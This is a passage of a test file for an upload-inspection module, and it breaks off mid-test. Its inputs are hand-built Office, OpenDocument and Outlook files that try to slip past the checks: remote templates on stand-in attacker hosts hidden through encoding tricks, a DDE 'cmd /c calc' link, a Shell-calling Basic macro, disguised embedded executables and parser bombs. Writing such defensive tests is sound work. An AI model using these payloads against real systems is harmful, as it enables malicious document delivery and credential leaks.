import { describe, expect, it } from 'vitest'
import { inspectFile, REFUSED } from '../../supabase/functions/_shared/file-inspection.ts'

// The Office, OpenDocument and Outlook side of the upload checks: files built by hand to walk around them.

const text = (s: string) => Uint8Array.from(s, (c) => c.charCodeAt(0))
const bytesOf = (content: string | Uint8Array) => (typeof content === 'string' ? text(content) : content)
const join = (...parts: Uint8Array[]) => {
  const out = new Uint8Array(parts.reduce((sum, p) => sum + p.length, 0))
  let at = 0
  for (const part of parts) {
    out.set(part, at)
    at += part.length
  }
  return out
}
const le = (value: number, bytes: number) => Uint8Array.from({ length: bytes }, (_, i) => (value >>> (8 * i)) & 0xff)
const utf16 = (s: string) => Uint8Array.from([...s].flatMap((c) => [c.charCodeAt(0), 0]))
const pack = async (content: Uint8Array) =>
  new Uint8Array(await new Response(new Blob([content as BlobPart]).stream().pipeThrough(new CompressionStream('deflate-raw'))).arrayBuffer())

/** A small zip: each file stored as it is, or deflated when `packed`. `aliases` more names all lead to the last file's bytes. */
async function zip(files: Record<string, string | Uint8Array>, packed = false, aliases: string[] = []): Promise<Uint8Array> {
  const local: Uint8Array[] = []
  const directory: Uint8Array[] = []
  let offset = 0
  let last = new Uint8Array(0)
  for (const [name, content] of Object.entries(files)) {
    const raw = bytesOf(content)
    const data = packed ? await pack(raw) : raw
    const method = packed ? 8 : 0
    const header = join(text('PK\x03\x04'), le(20, 2), le(0, 2), le(method, 2), le(0, 8), le(data.length, 4), le(raw.length, 4), le(name.length, 2), le(0, 2), text(name))
    local.push(header, data)
    last = join(le(20, 2), le(20, 2), le(0, 2), le(method, 2), le(0, 8), le(data.length, 4), le(raw.length, 4))
    directory.push(join(text('PK\x01\x02'), last, le(name.length, 2), le(0, 12), le(offset, 4), text(name)))
    for (const alias of aliases.length > 0 && name === Object.keys(files).at(-1) ? aliases : []) {
      directory.push(join(text('PK\x01\x02'), last, le(alias.length, 2), le(0, 12), le(offset, 4), text(alias)))
    }
    offset += header.length + data.length
  }
  const dir = join(...directory)
  return join(...local, dir, text('PK\x05\x06'), le(0, 4), le(directory.length, 2), le(directory.length, 2), le(dir.length, 4), le(offset, 4), le(0, 2))
}

const DOCX = { '[Content_Types].xml': '<Types/>', 'word/document.xml': '<w:document/>' }
const ODT = { mimetype: 'application/vnd.oasis.opendocument.text' }
const OLE_HEADER = Uint8Array.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1])
const END = 0xfffffffe
const FREE = 0xffffffff

/**
 * A file in the older Office container, as .doc, .xls and .msg are: storages and streams by path. Streams under
 * 4096 bytes are packed into the small-stream area in 64-byte pieces, as real files have them.
 */
function cfb(streams: Record<string, Uint8Array | string>): Uint8Array {
  const entries = [{ name: 'Root Entry', type: 5, data: new Uint8Array(0) as Uint8Array, children: [] as number[], start: END, size: 0 }]
  for (const [path, content] of Object.entries(streams)) {
    let at = 0
    const names = path.split('/')
    names.forEach((name, i) => {
      const last = i === names.length - 1
      let id = entries[at].children.find((c) => entries[c].name === name)
      if (id === undefined) {
        const data = last ? bytesOf(content) : new Uint8Array(0)
        id = entries.push({ name, type: last ? 2 : 1, data, children: [], start: END, size: data.length }) - 1
        entries[at].children.push(id)
      }
      at = id
    })
  }
  const padded = (data: Uint8Array, to: number) => {
    const out = new Uint8Array(Math.ceil(data.length / to) * to)
    out.set(data)
    return out
  }
  const smallTable: number[] = []
  const smallData: Uint8Array[] = []
  for (const entry of entries.filter((e) => e.type === 2 && e.size > 0 && e.size < 4096)) {
    const pieces = Math.ceil(entry.size / 64)
    entry.start = smallTable.length
    for (let i = 0; i < pieces; i++) smallTable.push(i === pieces - 1 ? END : entry.start + i + 1)
    smallData.push(padded(entry.data, 64))
  }
  const container = join(...smallData)
  const table: number[] = [0xfffffffd]
  const sectors = new Map<number, Uint8Array>()
  const place = (data: Uint8Array) => {
    const count = Math.ceil(data.length / 512)
    const start = table.length
    const whole = padded(data, 512)
    for (let i = 0; i < count; i++) {
      table.push(i === count - 1 ? END : start + i + 1)
      sectors.set(start + i, whole.subarray(i * 512, (i + 1) * 512))
    }
    return count > 0 ? start : END
  }
  const directoryStart = place(new Uint8Array(Math.ceil(entries.length / 4) * 512))
  const smallTableStart = place(join(...smallTable.map((n) => le(n, 4))))
  entries[0].start = place(container)
  entries[0].size = container.length
  for (const entry of entries.filter((e) => e.type === 2 && e.size >= 4096)) entry.start = place(entry.data)
  if (table.length > 128) throw new Error('too big for this small builder')
  const directory = join(...entries.map((entry, id) => {
    const parent = entries.find((e) => e.children.includes(id))
    const after = parent ? parent.children[parent.children.indexOf(id) + 1] : undefined
    const name = new Uint8Array(64)
    name.set(utf16(entry.name))
    return join(name, le((entry.name.length + 1) * 2, 2), Uint8Array.from([entry.type, 1]), le(FREE, 4), le(after ?? FREE, 4),
      le(entry.children[0] ?? FREE, 4), new Uint8Array(36), le(entry.start, 4), le(entry.size, 4), le(0, 4))
  }))
  padded(directory, 512).forEach((byte, i) => { sectors.get(directoryStart + Math.floor(i / 512))![i % 512] = byte })
  const header = join(OLE_HEADER, new Uint8Array(16), le(0x3e, 2), le(3, 2), le(0xfffe, 2), le(9, 2), le(6, 2), new Uint8Array(6),
    le(0, 4), le(1, 4), le(directoryStart, 4), le(0, 4), le(4096, 4), le(smallTableStart, 4), le(Math.ceil(smallTable.length / 128), 4),
    le(END, 4), le(0, 4), le(0, 4), ...Array.from({ length: 108 }, () => le(FREE, 4)))
  const fat = padded(join(...table.map((n) => le(n, 4)), ...Array.from({ length: 128 - table.length }, () => le(FREE, 4))), 512)
  return join(header, fat, ...Array.from({ length: table.length - 1 }, (_, i) => sectors.get(i + 1)!))
}

interface Node { name: string; blob?: number; size?: number; kids?: Node[] }

/**
 * A larger container laid out by hand, every stream in whole sectors (no small-stream area), so many entries
 * can share one stream's bytes, and a stream listed in `loops` has its chain come back to its start.
 */
function rawCfb(blobs: Uint8Array[], nodes: Node[], loops: number[] = []): Uint8Array {
  const entries: { name: string; type: number; start: number; size: number; child: number; right: number; blob?: number }[] = [
    { name: 'Root Entry', type: 5, start: END, size: 0, child: FREE, right: FREE },
  ]
  const add = (list: Node[]): number => {
    let first = FREE
    let previous = -1
    for (const node of list) {
      const id = entries.push({ name: node.name, type: node.kids ? 1 : 2, start: END, size: node.size ?? 0, child: FREE, right: FREE, blob: node.blob }) - 1
      if (previous < 0) first = id
      else entries[previous].right = id
      previous = id
      if (node.kids) entries[id].child = add(node.kids)
    }
    return first
  }
  entries[0].child = add(nodes)
  const counts = blobs.map((b) => Math.ceil(b.length / 512))
  const directorySectors = Math.ceil(entries.length / 4)
  let fatSectors = 1
  while (fatSectors * 128 < fatSectors + counts.reduce((a, b) => a + b, 0) + directorySectors) fatSectors++
  const table: number[] = Array.from({ length: fatSectors }, () => 0xfffffffd)
  const starts = counts.map((count, blob) => {
    const start = table.length
    for (let i = 0; i < count; i++) table.push(i === count - 1 ? (loops.includes(blob) ? start : END) : table.length + 1)
    return start
  })
  const directoryStart = table.length
  for (let i = 0; i < directorySectors; i++) table.push(i === directorySectors - 1 ? END : table.length + 1)
  for (const entry of entries) {
    if (entry.blob === undefined) continue
    entry.start = starts[entry.blob]
    entry.size ||= blobs[entry.blob].length
  }
  const padded = (data: Uint8Array) => join(data, new Uint8Array((512 - (data.length % 512)) % 512))
  const directory = padded(join(...entries.map((entry) => {
    const name = new Uint8Array(64)
    name.set(utf16(entry.name))
    return join(name, le((entry.name.length + 1) * 2, 2), Uint8Array.from([entry.type, 1]), le(FREE, 4), le(entry.right, 4),
      le(entry.child, 4), new Uint8Array(36), le(entry.start, 4), le(entry.size, 4), le(0, 4))
  })))
  const header = join(OLE_HEADER, new Uint8Array(16), le(0x3e, 2), le(3, 2), le(0xfffe, 2), le(9, 2), le(6, 2), new Uint8Array(6),
    le(0, 4), le(fatSectors, 4), le(directoryStart, 4), le(0, 4), le(0, 4), le(END, 4), le(0, 4), le(END, 4), le(0, 4),
    ...Array.from({ length: 109 }, (_, i) => le(i < fatSectors ? i : FREE, 4)))
  const fat = join(...table.map((n) => le(n, 4)), ...Array.from({ length: fatSectors * 128 - table.length }, () => le(FREE, 4)))
  return join(header, fat, ...blobs.map(padded), directory)
}

const packaged = (name: string) => `\x02\0\0\0\x02\0${name}\0C:\\Temp\\${name}\0`
const rel = (type: string, target: string, more = '') =>
  `<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/${type}" Target="${target}"${more}/>`
const docxWith = (relationships: string, more: Record<string, string | Uint8Array> = {}, relsName = 'word/_rels/document.xml.rels') =>
  zip({ ...DOCX, [relsName]: `<Relationships>${relationships}</Relationships>`, ...more })

describe('the older container read safely', () => {
  it('refuses a stream whose chain of sectors comes back on itself', async () => {
    // Ten sectors whose last leads back to the first, said to be twice as long: read round and round, it looked whole.
    const looped = rawCfb([text('x'.repeat(5000))], [{ name: 'Workbook', blob: 0, size: 10_000 }], [0])
    expect(await inspectFile(looped, 'a.xls')).toBe(REFUSED.unreadable)
    expect(await inspectFile(rawCfb([text('x'.repeat(5000))], [{ name: 'Workbook', blob: 0 }]), 'a.xls')).toBeNull()
  })

  it('refuses a small stream whose pieces come back on themselves', async () => {
    const file = cfb({ '\x01Ole10Native': 'x'.repeat(200), Other: 'y'.repeat(3000) })
    const view = new DataView(file.buffer)
    // The table of small pieces, and the directory, where the header says they are.
    const pieces = (view.getUint32(60, true) + 1) * 512
    const directory = (view.getUint32(48, true) + 1) * 512
    view.setUint32(pieces + 3 * 4, 0, true)
    view.setUint32(directory + 128 + 120, 1000, true)
    expect(await inspectFile(file, 'a.doc')).toBe(REFUSED.unreadable)
  })

  it('reads one upload no more than once over, however its messages are nested', async () => {
    // A message whose 1,900 workbooks all name the same 32 KB: just under what one upload may read.
    const inner = rawCfb([new Uint8Array(32 * 1024)], Array.from({ length: 1900 }, () => ({ name: 'Workbook', blob: 0 })))
    expect(await inspectFile(inner, 'a.msg')).toBeNull()
    // Attached twice, it is twice that, which once was read in full for each copy.
    const attached = (i: number) => ({
      name: `__attach_version1.0_#0000000${i}`,
      kids: [{ name: '__substg1.0_3707001F', blob: 0 }, { name: '__substg1.0_37010102', blob: 1 }],
    })
    const outer = rawCfb([utf16('Forwarded.msg'), inner], [attached(0), attached(1)])
    expect(await inspectFile(outer, 'a.msg')).toBe(REFUSED.unreadable)
  })
})

describe('the newer Office files read as Office reads them', () => {
  it('refuses parts laid over each other, which would be unpacked again and again', async () => {
    const aliases = Array.from({ length: 1000 }, (_, i) => `word/_rels/x${i}.xml.rels`)
    const file = await zip({ ...DOCX, 'word/_rels/document.xml.rels': `<Relationships>${' '.repeat(4000)}</Relationships>` }, false, aliases)
    expect(await inspectFile(file, 'a.docx')).toBe(REFUSED.unreadable)
    // Each named once, the same parts are ordinary.
    expect(await inspectFile(await zip({ ...DOCX, 'word/_rels/document.xml.rels': `<Relationships>${' '.repeat(4000)}</Relationships>` }), 'a.docx')).toBeNull()
  })

  it('reads a relationship file however its name is written', async () => {
    const file = await docxWith(rel('image', '\\\\10.0.0.5\\s\\a.png', ' TargetMode="External"'), {}, 'word/_rels/document.xml.RELS')
    expect(await inspectFile(file, 'a.docx')).toBe(REFUSED.template)
  })

  it('takes a picture as a link only when its own type says so', async () => {
    const external = ' TargetMode="External"'
    // A picture whose address only ends in /hyperlink, or with a decoy type Office ignores.
    expect(await inspectFile(await docxWith(rel('image', '\\\\attacker.example\\s/hyperlink', external)), 'a.docx')).toBe(REFUSED.template)
    const decoy = `<Relationship Id="rId9" x:Type="http://x/hyperlink" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="\\\\attacker\\s\\a.png"${external}/>`
    expect(await inspectFile(await docxWith(decoy), 'a.docx')).toBe(REFUSED.template)
    // A safe address before the real one is not the only one read.
    const twice = `<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" x:Target="media/a.png" Target="\\\\attacker\\s\\a.png"${external}/>`
    expect(await inspectFile(await docxWith(twice), 'a.docx')).toBe(REFUSED.template)
    // A real link to a file share is still only a link.
    expect(await inspectFile(await docxWith(rel('hyperlink', '\\\\server\\share\\plan.docx', external)), 'a.docx')).toBeNull()
  })

  it('refuses a template on a file share written with %5C', async () => {
    const file = await docxWith(rel('attachedTemplate', '%5C%5Cattacker%5Cs%5Ct.dotm', ' TargetMode="External"'), {}, 'word/_rels/settings.xml.rels')
    expect(await inspectFile(file, 'a.docx')).toBe(REFUSED.template)
  })

  it('reads an embedded object wherever the document keeps it', async () => {
    const object = cfb({ '\x01Ole10Native': packaged('invoice.pdf.exe') })
    expect(await inspectFile(await docxWith(rel('oleObject', 'media/image9.bin'), { 'word/media/image9.bin': object }), 'a.docx')).toBe(REFUSED.program)
    expect(await inspectFile(await docxWith(rel('oleObject', '/word/media/image9.bin'), { 'word/media/image9.bin': object }, 'word/_rels/document.xml.rels'), 'a.docx')).toBe(REFUSED.program)
    const fine = cfb({ '\x01Ole10Native': packaged('terms.pdf') })
    expect(await inspectFile(await docxWith(rel('oleObject', 'media/image9.bin'), { 'word/media/image9.bin': fine }), 'a.docx')).toBeNull()
  })

  it('opens an embedded document to look for macros', async () => {
    const workbook = cfb({ Workbook: 'x', '_VBA_PROJECT_CUR/VBA/dir': 'x' })
    expect(await inspectFile(await zip({ ...DOCX, 'word/embeddings/oleObject1.bin': workbook }), 'a.docx')).toBe(REFUSED.macros)
    const xlsm = await zip({ '[Content_Types].xml': '<Types/>', 'xl/workbook.xml': '<workbook/>', 'xl/vbaProject.bin': 'x' })
    expect(await inspectFile(await zip({ ...DOCX, 'word/embeddings/Microsoft_Excel_Macro-Enabled_Worksheet1.xlsm': xlsm }), 'a.docx')).toBe(REFUSED.macros)
    const plain = cfb({ Workbook: 'x' })
    expect(await inspectFile(await zip({ ...DOCX, 'word/embeddings/oleObject1.bin': plain }), 'a.docx')).toBeNull()
  })

  describe('text Word imports as it opens (altChunk)', () => {
    const chunk = (name: string, content: string) => docxWith(rel('aFChunk', name), { [`word/${name}`]: content }, 'word/_rels/document.xml.rels')

    it('holds rich text to the rules rich text has on its own', async () => {
      expect(await inspectFile(await chunk('afchunk.rtf', '{\\rtf1{\\object\\objemb{\\*\\objdata 0105}}}'), 'a.docx')).toBe(REFUSED.rtfObject)
      expect(await inspectFile(await chunk('afchunk.rtf', '{\\rtf1{\\*\\template \\\\\\\\server\\\\s\\\\t.dotm}Hello}'), 'a.docx')).toBe(REFUSED.template)
      expect(await inspectFile(await chunk('afchunk.rtf', '{\\rtf1\\ansi Hello}'), 'a.docx')).toBeNull()
    })

    it('refuses a web page that names another computer, in plain HTML or packed in an MHT', async () => {
      expect(await inspectFile(await chunk('afchunk.htm', '<html><body><img src="\\\\server\\s\\x.png"></body></html>'), 'a.docx')).toBe(REFUSED.template)
      const mht = 'MIME-Version: 1.0\r\nContent-Type: multipart/related; boundary="b"\r\n\r\n--b\r\nContent-Type: text/html\r\nContent-Transfer-Encoding: quoted-printable\r\n\r\n<img src=3D"file://server/s/x.png">\r\n--b--\r\n'
      expect(await inspectFile(await chunk('afchunk.mht', mht), 'a.docx')).toBe(REFUSED.template)
      const b64 = `MIME-Version: 1.0\r\nContent-Type: multipart/related; boundary="b"\r\n\r\n--b\r\nContent-Type: text/html\r\nContent-Transfer-Encoding: base64\r\n\r\n${btoa('<img src="//server/s/x.png">')}\r\n--b--\r\n`
      expect(await inspectFile(await chunk('afchunk.mht', b64), 'a.docx')).toBe(REFUSED.template)
      // An exported page, its pictures inside it or on the web, is ordinary.
      expect(await inspectFile(await chunk('afchunk.htm', '<html><body><img src="file:///C:/fake/image0.png"><img src="https://example.com/a.png"><p>Total = 5</p></body></html>'), 'a.docx')).toBeNull()
    })
  })
})

describe('OpenDocument files hold to the same rules', () => {
  const odt = (content: string, more: Record<string, string | Uint8Array> = {}, packed = false) =>
    zip({ ...ODT, 'content.xml': `<office:document-content><office:body><office:text>${content}</office:text></office:body></office:document-content>`, ...more }, packed)

  it('refuses a picture, section or object fetched from another computer', async () => {
    expect(await inspectFile(await odt('<draw:frame><draw:image xlink:href="\\\\attacker\\s\\a.png"/></draw:frame>'), 'a.odt')).toBe(REFUSED.template)
    expect(await inspectFile(await odt('<draw:image q:href="file://attacker/s/a.png"/>'), 'a.odt')).toBe(REFUSED.template)
    expect(await inspectFile(await odt('<text:section><text:section-source xlink:href="https://evil.example/part.odt"/></text:section>'), 'a.odt')).toBe(REFUSED.template)
    expect(await inspectFile(await odt('<draw:object-ole xlink:href="&#x2F;&#x2F;attacker/s/x"/>'), 'a.odt')).toBe(REFUSED.template)
    const styles = '<office:document-styles><style:background-image xlink:href="//attacker/s/bg.png"/></office:document-styles>'
    expect(await inspectFile(await odt('<text:p/>', { 'styles.xml': styles }), 'a.odt')).toBe(REFUSED.template)
  })

  it('takes links to click, pictures inside the file and pictures on the web', async () => {
    const content = '<text:p><text:a xlink:href="\\\\server\\share\\plan.odt">plan</text:a></text:p>' +
      '<draw:frame><draw:image xlink:href="Pictures/1.png"/></draw:frame><draw:image xlink:href="https://example.com/logo.png"/>'
    expect(await inspectFile(await odt(content), 'a.odt')).toBeNull()
  })

  it('reads all of a long one, a piece at a time', async () => {
    const rows = '<table:table-row><table:table-cell office:value-type="float" office:value="1"><text:p>1</text:p></table:table-cell></table:table-row>'.repeat(40_000)
    const sheet = (end: string) => zip({ mimetype: 'application/vnd.oasis.opendocument.spreadsheet', 'content.xml': `<office:document-content><table:table>${rows}</table:table>${end}</office:document-content>` }, true)
    expect(await inspectFile(await sheet('<draw:image xlink:href="\\\\attacker\\s\\a.png"/>'), 'a.ods')).toBe(REFUSED.template)
    expect(await inspectFile(await sheet(''), 'a.ods')).toBeNull()
  })

  it('reads an embedded object as its link names it', async () => {
    const object = cfb({ '\x01Ole10Native': packaged('run.exe') })
    expect(await inspectFile(await odt('<draw:object-ole xlink:href="./Object 1"/>', { 'Object 1': object }), 'a.odt')).toBe(REFUSED.program)
    const fine = cfb({ '\x01Ole10Native': packaged('terms.pdf') })
    expect(await inspectFile(await odt('<draw:object-ole xlink:href="./Object 1"/>', { 'Object 1': fine }), 'a.odt')).toBeNull()
  })
})

describe('an older Office file under a newer name', () => {
  it('is only locked when it really holds a locked file', async () => {
    // A macro project with the locked file's name written in it, but no locked file.
    const pretend = cfb({ WordDocument: '\0'.repeat(64), 'Macros/VBA/dir': utf16('EncryptedPackage') })
    expect(await inspectFile(pretend, 'a.docx')).toBe(REFUSED.mismatch)
    // With the contents check off, it is still checked for what it is.
    expect(await inspectFile(pretend, 'a.docx', ['contents', 'locked'])).toBe(REFUSED.macros)
    const locked = cfb({ EncryptionInfo: '\x04\x00\x04\x00', EncryptedPackage: 'locked bytes' })
    expect(await inspectFile(locked, 'a.xlsx')).toBe(REFUSED.locked)
  })
})

describe('an Office document saved as XML', () => {
  const flat = (parts: string) => text(`<?xml version="1.0"?><?mso-application progid="Word.Document"?><pkg:package xmlns:pkg="http://schemas.microsoft.com/office/2006/xmlPackage">${parts}</pkg:package>`)
  const relsPart = (relationship: string) =>
    `<pkg:part pkg:name="/word/_rels/settings.xml.rels" pkg:contentType="application/vnd.openxmlformats-package.relationships+xml"><pkg:xmlData><Relationships>${relationship}</Relationships></pkg:xmlData></pkg:part>`

  it('refuses a template or object fetched from elsewhere', async () => {
    expect(await inspectFile(flat(relsPart(rel('attachedTemplate', '\\\\10.0.0.5\\s\\t.dotm', ' TargetMode="External"'))), 'a.xml')).toBe(REFUSED.template)
    expect(await inspectFile(text('<?mso-application progid="Word.Document"?><w:wordDocument><w:docPr><w:attachedTemplate w:val="\\\\host\\share\\t.dot"/></w:docPr></w:wordDocument>'), 'a.xml')).toBe(REFUSED.template)
    // The author's own template, and a link to click, are ordinary.
    expect(await inspectFile(flat(relsPart(rel('attachedTemplate', 'file:///C:\\Users\\me\\Normal.dotm', ' TargetMode="External"'))), 'a.xml')).toBeNull()
    expect(await inspectFile(flat(relsPart(rel('hyperlink', '\\\\server\\share\\plan.docx', ' TargetMode="External"'))), 'a.xml')).toBeNull()
  })

  it('refuses a program carried inside it', async () => {
    expect(await inspectFile(flat('<pkg:part pkg:name="/word/media/run.exe"><pkg:binaryData>TVo=</pkg:binaryData></pkg:part>'), 'a.xml')).toBe(REFUSED.program)
    const object = cfb({ '\x01Ole10Native': packaged('invoice.exe') })
    const base64 = btoa(String.fromCharCode(...object)).replace(/.{76}/g, '$&\n')
    const part = (data: string) => `<pkg:part pkg:name="/word/embeddings/oleObject1.bin" pkg:contentType="application/vnd.openxmlformats-officedocument.oleObject"><pkg:binaryData>${data}</pkg:binaryData></pkg:part>`
    expect(await inspectFile(flat(part(base64)), 'a.xml')).toBe(REFUSED.program)
    const fine = cfb({ '\x01Ole10Native': packaged('terms.pdf') })
    expect(await inspectFile(flat(part(btoa(String.fromCharCode(...fine)))), 'a.xml')).toBeNull()
  })

  it('takes plain data and ordinary Office XML', async () => {
    expect(await inspectFile(text('<?mso-application progid="Excel.Sheet"?><Workbook><Worksheet><Table><Row><Cell><Data>1</Data></Cell></Row></Table></Worksheet></Workbook>'), 'a.xml')).toBeNull()
    expect(await inspectFile(text('<notes><link href="\\\\server\\share"/></notes>'), 'a.xml')).toBeNull()
  })
})

describe('a relationship is read as a parser reads it', () => {
  const external = ' TargetMode="External"'
  const settings = (relationship: string) => docxWith(relationship, {}, 'word/_rels/settings.xml.rels')

  it('reads a value past a ">" inside its quotes', async () => {
    expect(await inspectFile(await settings(rel('attachedTemplate', 'https://evil.example/t.dotm#>', external)), 'a.docx')).toBe(REFUSED.template)
    const before = `<Relationship Id="rId9" x:Note="a>b" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/t.dotm"/>`
    expect(await inspectFile(await settings(before), 'a.docx')).toBe(REFUSED.template)
    expect(await inspectFile(await docxWith(rel('image', '\\\\attacker\\s\\a.png?>', external)), 'a.docx')).toBe(REFUSED.template)
  })

  it('refuses a tag whose attributes cannot all be read, or that declares entities', async () => {
    expect(await inspectFile(await settings('<Relationship Id="rId9" Target="x" junk/>'), 'a.docx')).toBe(REFUSED.unreadable)
    expect(await inspectFile(await settings('<Relationship Id="rId9" Target="x/>'), 'a.docx')).toBe(REFUSED.unreadable)
    const entity = `<!DOCTYPE r [<!ENTITY t "https://evil.example/t.dotm">]>${rel('attachedTemplate', '&t;', external)}`
    expect(await inspectFile(await settings(entity), 'a.docx')).toBe(REFUSED.unreadable)
  })

  it('reads a prefix of any length, in any letters', async () => {
    const long = 'a'.repeat(65)
    const prefixed = `<${long}:Relationship xmlns:${long}="http://schemas.openxmlformats.org/package/2006/relationships" Id="rId9" Type="http://x/attachedTemplate" Target="\\\\attacker\\s\\t.dotm"${external}/>`
    expect(await inspectFile(await settings(prefixed), 'a.docx')).toBe(REFUSED.template)
    // é as UTF-8 bytes.
    const accented = `<\u00c3\u00a9:Relationship Id="rId9" Type="http://x/attachedTemplate" Target="https://evil.example/t.dotm"/>`
    expect(await inspectFile(await settings(accented), 'a.docx')).toBe(REFUSED.template)
  })

  it('reads character references with any number of digits', async () => {
    expect(await inspectFile(await settings(rel('attachedTemplate', '&#00000104;ttps://evil.example/t.dotm', external)), 'a.docx')).toBe(REFUSED.template)
    expect(await inspectFile(await docxWith(rel('image', '&#00000092;&#x000005c;attacker\\s\\a.png', external)), 'a.docx')).toBe(REFUSED.template)
    const padded = `<Relationship Id="rId9" Type="http://x/attachedTemplat&#00000101;" Target="https://evil.example/t.dotm"${external}/>`
    expect(await inspectFile(await settings(padded), 'a.docx')).toBe(REFUSED.template)
  })
})

describe('text in an encoding of its own', () => {
  const utf16le = (s: string) => join(Uint8Array.of(0xff, 0xfe), utf16(s))
  const odtWith = (content: string | Uint8Array) => zip({ ...ODT, 'content.xml': content })

  it('reads OpenDocument content written in two-byte text', async () => {
    const content = '<office:document-content><draw:image xlink:href="\\\\attacker\\s\\a.png"/></office:document-content>'
    expect(await inspectFile(await odtWith(utf16le(content)), 'a.odt')).toBe(REFUSED.template)
    expect(await inspectFile(await odtWith(utf16le(content)), 'a.odt', ['templates'])).toBeNull()
  })

  it('refuses content in an encoding it does not read', async () => {
    // Four-byte text, one-byte text with zeros in it, and an encoding named that isn't the one it is in.
    expect(await inspectFile(await odtWith(join(Uint8Array.of(0xff, 0xfe, 0, 0), utf16('<x/>'))), 'a.odt')).toBe(REFUSED.unreadable)
    expect(await inspectFile(await odtWith(join(text('<x a="'), Uint8Array.of(0), text('"/>'))), 'a.odt')).toBe(REFUSED.unreadable)
    expect(await inspectFile(await odtWith('<?xml version="1.0" encoding="UTF-7"?><x/>'), 'a.odt')).toBe(REFUSED.unreadable)
    expect(await inspectFile(await odtWith('+ADw-x/+AD4-'), 'a.odt')).toBe(REFUSED.unreadable)
    expect(await inspectFile(await odtWith('<?xml version="1.0" encoding="UTF-8"?><x/>'), 'a.odt')).toBeNull()
  })

  it('reads a web page Word imports written in two-byte text', async () => {
    const page = utf16le('<html><body><img src="\\\\attacker\\s\\x.png"></body></html>')
    const file = await docxWith(rel('aFChunk', 'afchunk.htm'), { 'word/afchunk.htm': page })
    expect(await inspectFile(file, 'a.docx')).toBe(REFUSED.template)
    const utf7 = await docxWith(rel('aFChunk', 'afchunk.htm'), { 'word/afchunk.htm': '<html><head><meta charset="utf-7"></head><body>+AFwAXA-attacker</body></html>' })
    expect(await inspectFile(utf7, 'a.docx')).toBe(REFUSED.unreadable)
  })

  it('reads a web page\'s references as a browser does', async () => {
    const page = (src: string) => docxWith(rel('aFChunk', 'afchunk.htm'), { 'word/afchunk.htm': `<html><body><img src="${src}"></body></html>` })
    expect(await inspectFile(await page('&#92&#92attacker&#92s&#92x.png'), 'a.docx')).toBe(REFUSED.template)
    expect(await inspectFile(await page('&bsol;&bsol;attacker&bsol;s&bsol;x.png'), 'a.docx')).toBe(REFUSED.template)
    expect(await inspectFile(await page('&#00000092;&#00000092;attacker\\s\\x.png'), 'a.docx')).toBe(REFUSED.template)
    expect(await inspectFile(await page('https://example.com/a.png?x=1&amp;y=2'), 'a.docx')).toBeNull()
  })
})

describe('OpenDocument read whatever its prefixes and however it keeps macros', () => {
  const odt = (content: string) => zip({ ...ODT, 'content.xml': `<office:document-content>${content}</office:document-content>` })

  it('reads an href under a prefix of any length', async () => {
    const long = 'x'.repeat(65)
    expect(await inspectFile(await odt(`<draw:image xmlns:${long}="http://www.w3.org/1999/xlink" ${long}:href="\\\\attacker\\s\\a.png"/>`), 'a.odt')).toBe(REFUSED.template)
    expect(await inspectFile(await odt('<draw:image \u00c3\u00a9:href="\\\\attacker\\s\\a.png"/>'), 'a.odt')).toBe(REFUSED.template)
    expect(await inspectFile(await odt('<draw:image xlink:href="&#00000092;&#00000092;attacker\\s\\a.png"/>'), 'a.odt')).toBe(REFUSED.template)
  })

  it('refuses Basic kept inline in its content', async () => {
    const basic = '<office:scripts><office:script script:language="ooo:Basic"><ooo:libraries><ooo:library-embedded ooo:name="Standard">' +
      '<ooo:module ooo:name="M"><ooo:source-code>Sub Main: Shell("calc"): End Sub</ooo:source-code></ooo:module></ooo:library-embedded></ooo:libraries></office:script></office:scripts>'
    expect(await inspectFile(await odt(basic), 'a.odt')).toBe(REFUSED.macros)
    // The empty list of scripts every document carries is ordinary.
    expect(await inspectFile(await odt('<office:scripts/><office:body/>'), 'a.odt')).toBeNull()
  })
})

describe('a workbook\'s links to other programs', () => {
  const XLSX = { '[Content_Types].xml': '<Types/>', 'xl/workbook.xml': '<workbook/>' }

  it('refuses a DDE link, wherever the workbook keeps it', async () => {
    const dde = '<externalLink><ddeLink ddeService="cmd" ddeTopic="/c calc"><ddeItems/></ddeLink></externalLink>'
    expect(await inspectFile(await zip({ ...XLSX, 'xl/externalLinks/externalLink1.xml': dde }), 'a.xlsx')).toBe(REFUSED.template)
    const rels = '<Relationships><Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/externalLink" Target="links/one.xml"/></Relationships>'
    expect(await inspectFile(await zip({ ...XLSX, 'xl/_rels/workbook.xml.rels': rels, 'xl/links/one.xml': dde.replaceAll('ddeLink', 'x:ddeLink') }, true), 'a.xlsx')).toBe(REFUSED.template)
  })

  it('takes a link to another workbook', async () => {
    const book = '<externalLink><externalBook r:id="rId1"><sheetNames><sheetName val="Sheet1"/></sheetNames></externalBook></externalLink>'
    expect(await inspectFile(await zip({ ...XLSX, 'xl/externalLinks/externalLink1.xml': book }), 'a.xlsx')).toBeNull()
  })
})

describe('files inside the older Office files and Outlook messages', () => {
  const xlsm = () => zip({ '[Content_Types].xml': '<Types/>', 'xl/workbook.xml': '<workbook/>', 'xl/vbaProject.bin': 'x' })
  const xlsx = () => zip({ '[Content_Types].xml': '<Types/>', 'xl/workbook.xml': '<workbook/>' })

  it('opens a newer Office document embedded in an older one', async () => {
    expect(await inspectFile(cfb({ WordDocument: '\0'.repeat(64), 'ObjectPool/_1/Package': await xlsm() }), 'a.doc')).toBe(REFUSED.macros)
    expect(await inspectFile(cfb({ Workbook: 'x', 'MBD0001/Package': await xlsm() }), 'a.xls')).toBe(REFUSED.macros)
    expect(await inspectFile(cfb({ WordDocument: '\0'.repeat(64), 'ObjectPool/_1/Package': await xlsx() }), 'a.doc')).toBeNull()
  })

  const message = (name: string, data?: Uint8Array) => cfb({
    '__attach_version1.0_#00000000/__substg1.0_3707001F': utf16(name),
    ...(data ? { '__attach_version1.0_#00000000/__substg1.0_37010102': data } : {}),
  })

  it('holds an attachment to the rules it would be held to uploaded on its own', async () => {
    expect(await inspectFile(message('Invoice.docm'), 'a.msg')).toBe(REFUSED.macros)
    expect(await inspectFile(message('Figures.xlsx', await xlsm()), 'a.msg')).toBe(REFUSED.macros)
